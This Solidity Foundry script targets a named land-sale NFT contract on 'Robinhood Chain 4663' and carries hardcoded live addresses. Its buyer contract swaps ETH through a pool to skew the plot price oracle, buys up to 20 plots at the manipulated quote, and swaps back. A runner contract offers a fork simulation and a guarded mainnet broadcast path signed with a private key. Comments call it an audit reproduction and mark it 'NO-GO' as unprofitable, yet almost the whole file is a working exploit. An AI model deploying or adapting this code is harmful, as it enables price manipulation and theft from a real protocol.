// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// EX-411 Robin / RobinLand (Robinhood Chain 4663) guarded execution script.
// WARNING: VERDICT IS NO-GO. The "discount" is non-cash list-price value on
// illiquid ERC-721 plots with zero observed secondary transfers; Forest yield
// cannot repay acquisition cost. Broadcast path requires EXPLICIT acknowledgement.
// DEFAULT IS DRY-RUN / FORK SIMULATION. No keys in files.
// Guarded broadcast requires: run.sh --broadcast AND CONFIRM_BROADCAST=YES AND
// ACKNOWLEDGE_NEGATIVE_EV=YES AND PRIVATE_KEY env.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ILand {
    function available(uint256 plotId) external view returns (bool);
    function quote(uint256 plotId) external view returns (uint256 robinAmount, uint256 usdCents);
    function buy(uint256 plotId, uint8 species, uint256 maxRobin) external;
    function ownerOf(uint256 tokenId) external view returns (address);
    function regionOf(uint256 plotId) external pure returns (uint8);
    function transferFrom(address from, address to, uint256 tokenId) external;
}

interface IFeed {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
}

struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }

interface IPoolManager {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey calldata key, SwapParams calldata params, bytes calldata hookData) external returns (int256 delta);
    function sync(address currency) external;
    function settle() external payable returns (uint256 paid);
    function take(address currency, address to, uint256 amount) external;
}

interface IUnlockCallback { function unlockCallback(bytes calldata data) external returns (bytes memory); }

/// @notice Self-contained buyer for audit reproduction only. Acquires plots to itself
///         via the manipulated spot quote and pays the net ETH cost. NO-GO: plots are illiquid.
contract RobinLandBuyer is IUnlockCallback {
    address internal constant LAND = 0xC492196998a04F716Fad2427cfCb58DD798f7385;
    address internal constant ROBIN = 0x627869916E7a9DB463679cAb838A614D8F09cad1;
    address internal constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address internal constant HOOK = 0xE5e702641Ea86F4ae6cC3cDaeD2B886f976Be044;
    uint160 internal constant MIN_SQRT_PLUS_ONE = 4295128740;
    uint160 internal constant MAX_SQRT_MINUS_ONE = 1461446703485210103287273052203988822378723970341;

    address public immutable owner;
    uint256[] public boughtIds;
    PoolKey internal robinKey;

    event Bought(uint256 indexed plotId, uint256 cents, uint256 robinSpent);
    event AttackSummary(uint256 ethIn, uint256 ethOut, uint256 robinSpent, uint256 plots);

    constructor() {
        owner = msg.sender;
        robinKey = PoolKey({currency0: address(0), currency1: ROBIN, fee: 0, tickSpacing: 200, hooks: HOOK});
    }

    function _amount0(int256 delta) internal pure returns (int128 a) { assembly { a := sar(128, delta) } }
    function _amount1(int256 delta) internal pure returns (int128 a) { assembly { a := signextend(15, delta) } }

    function attack(uint256 want) external payable {
        require(msg.sender == owner, "only owner");
        require(msg.value > 0, "send ETH");
        delete boughtIds;
        IERC20(ROBIN).approve(LAND, type(uint256).max);
        (bool ok, bytes memory ret) = PM.call(abi.encodeWithSelector(IPoolManager.unlock.selector, abi.encode(msg.value, want)));
        if (!ok) { assembly { revert(add(ret, 32), mload(ret)) } }
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == PM, "only pool manager");
        (uint256 ethIn, uint256 want) = abi.decode(data, (uint256, uint256));
        int256 d1 = IPoolManager(PM).swap(
            robinKey,
            SwapParams({zeroForOne: true, amountSpecified: -int256(ethIn), sqrtPriceLimitX96: MIN_SQRT_PLUS_ONE}),
            ""
        );
        int128 a0 = _amount0(d1);
        int128 a1 = _amount1(d1);
        require(a0 < 0 && a1 > 0, "swap1 delta");
        uint256 ethOwed1 = uint256(int256(-a0));
        uint256 robinOut = uint256(int256(a1));
        IPoolManager(PM).sync(address(0));
        IPoolManager(PM).settle{value: ethOwed1}();
        IPoolManager(PM).take(ROBIN, address(this), robinOut);

        uint256 spentTotal;
        for (uint256 id = 500; id >= 1 && boughtIds.length < want; id--) {
            if (!ILand(LAND).available(id)) continue;
            (uint256 q, uint256 cents) = ILand(LAND).quote(id);
            uint8 species = ILand(LAND).regionOf(id) * 2;
            uint256 balBefore = IERC20(ROBIN).balanceOf(address(this));
            ILand(LAND).buy(id, species, type(uint256).max);
            uint256 spent = balBefore - IERC20(ROBIN).balanceOf(address(this));
            require(spent <= q, "overpaid");
            boughtIds.push(id);
            spentTotal += spent;
            emit Bought(id, cents, spent);
        }
        require(boughtIds.length == want, "not enough plots");

        uint256 rem = IERC20(ROBIN).balanceOf(address(this));
        int256 d2 = IPoolManager(PM).swap(
            robinKey,
            SwapParams({zeroForOne: false, amountSpecified: -int256(rem), sqrtPriceLimitX96: MAX_SQRT_MINUS_ONE}),
            ""
        );
        int128 b0s = _amount0(d2);
        int128 b1s = _amount1(d2);
        require(b0s > 0 && b1s < 0, "swap2 delta");
        uint256 b0 = uint256(int256(b0s));
        uint256 robinOwed = uint256(int256(-b1s));
        IPoolManager(PM).sync(ROBIN);
        require(IERC20(ROBIN).transfer(PM, robinOwed), "robin transfer");
        IPoolManager(PM).settle();
        uint256 ethOut = b0;
        IPoolManager(PM).take(address(0), address(this), ethOut);
        emit AttackSummary(ethIn, ethOut, spentTotal, boughtIds.length);
        return abi.encode(robinOwed, ethOut);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function plotCount() external view returns (uint256) { return boughtIds.length; }

    function sweepEth(address payable to) external {
        require(msg.sender == owner, "only owner");
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "eth sweep failed");
    }

    function rescuePlots(address to) external {
        require(msg.sender == owner, "only owner");
        for (uint256 i = 0; i < boughtIds.length; i++) {
            ILand(LAND).transferFrom(address(this), to, boughtIds[i]);
        }
    }

    receive() external payable {}
}

contract RobinLandOps {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant PIN = 149578176;
    address constant LAND = 0xC492196998a04F716Fad2427cfCb58DD798f7385;
    address constant FOREST = 0x61011787860C7d06bBDb82F48261c2dcB28bb9EC;
    address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant FEED = 0x78F3556b67E17Df817D51Ef5a990cDaF09E8d3A9;
    address constant ROBIN = 0x627869916E7a9DB463679cAb838A614D8F09cad1;
    bytes32 constant H_LAND = 0x8229435f321e93306060018160dc71243f167a26e01d31794bf9748f866600f9;
    bytes32 constant H_FOREST = 0x1961a5104a0c2760de6b38c5b63dcd49f06f0cee85fd1c9c88367a3d3035ddac;
    bytes32 constant H_PM = 0xbd3881180b547f5fe817545743cfb4343e96b1bc6640dcd70c106b0066e95626;

    uint256 constant ETH_IN = 5 ether;
    uint256 constant WANT = 20;
    address constant SIM_ACTOR = address(0xBEEF);

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    function _emit(string memory k, uint256 v) internal { emit log_named_uint(k, v); }
    function _emitS(string memory k, string memory v) internal { emit log_named_string(k, v); }

    function _amount0(int256 delta) internal pure returns (int128 a) { assembly { a := sar(128, delta) } }
    function _amount1(int256 delta) internal pure returns (int128 a) { assembly { a := signextend(15, delta) } }

    function _codeHash(address a) internal view returns (bytes32 h) { assembly { h := extcodehash(a) } }

    function _preflight() internal view {
        require(block.chainid == 4663, "wrong chain: expected Robinhood Chain 4663");
        require(_codeHash(LAND) == H_LAND, "RobinLand code changed");
        require(_codeHash(FOREST) == H_FOREST, "RobinForest code changed");
        require(_codeHash(PM) == H_PM, "PoolManager code changed");
        (, int256 answer, , uint256 updatedAt,) = IFeed(FEED).latestRoundData();
        require(answer > 0 && block.timestamp - updatedAt <= 36 hours, "stale ETH/USD feed");
        (uint256 q, uint256 cents) = ILand(LAND).quote(482);
        require(cents == 55000 && q > 0, "unexpected plot 482 quote");
    }

    function run() external {
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL env required");
        string memory op = vm.envOr("OP", string("simulate"));
        bool dryRun = vm.envOr("DRY_RUN", true);
        _preflight();

        if (dryRun) {
            if (keccak256(bytes(op)) == keccak256(bytes("simulate"))) {
                _simulate(rpc);
            } else {
                _emitS("mode", "DRY_RUN_PREFLIGHT_ONLY_NO_GO");
                (uint256 q482, ) = ILand(LAND).quote(482);
                _emit("quote_482_robin", q482);
            }
            return;
        }

        string memory ack = vm.envOr("ACKNOWLEDGE_NEGATIVE_EV", string(""));
        require(keccak256(bytes(ack)) == keccak256(bytes("YES")), "NO-GO: broadcast requires ACKNOWLEDGE_NEGATIVE_EV=YES");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(sender.balance >= ETH_IN + 0.01 ether, "sender needs >= 5.01 ETH (5 ETH net attack + gas; NO-GO)");
        _emitS("warning", "NO-GO: acquiring illiquid plots at list-price discount is not realizable cash");
        vm.startBroadcast(pk);
        RobinLandBuyer buyer = new RobinLandBuyer();
        buyer.attack{value: ETH_IN}(WANT);
        vm.stopBroadcast();
    }

    function _simulate(string memory rpc) internal {
        vm.createSelectFork(rpc, PIN);
        _preflight();
        vm.deal(SIM_ACTOR, ETH_IN + 1 ether);
        vm.startPrank(SIM_ACTOR);
        uint256 startBal = SIM_ACTOR.balance;
        (uint256 qBefore, ) = ILand(LAND).quote(482);
        RobinLandBuyer buyer = new RobinLandBuyer();
        buyer.attack{value: ETH_IN}(WANT);
        buyer.sweepEth(payable(SIM_ACTOR));
        vm.stopPrank();
        uint256 endBal = SIM_ACTOR.balance;
        (uint256 qAfter, ) = ILand(LAND).quote(482);
        (, int256 answer, , uint256 updatedAt,) = IFeed(FEED).latestRoundData();
        _emit("sim_pin_block", PIN);
        _emit("sim_pin_timestamp", block.timestamp);
        _emit("sim_feed_answer", uint256(answer));
        _emit("sim_feed_updatedAt", updatedAt);
        _emit("sim_eth_in_wei", ETH_IN);
        _emit("sim_net_eth_cost_wei", startBal - endBal);
        _emit("sim_plots_bought", buyer.plotCount());
        _emit("sim_quote_482_before", qBefore);
        _emit("sim_quote_482_after", qAfter);
        _emit("sim_net_cost_usd_approx", (startBal - endBal) * 1571 / 1e18);
        _emitS("mode", "DRY_RUN_FORK_SIMULATION_ONLY_NO_BROADCAST_NO_GO");
    }
}
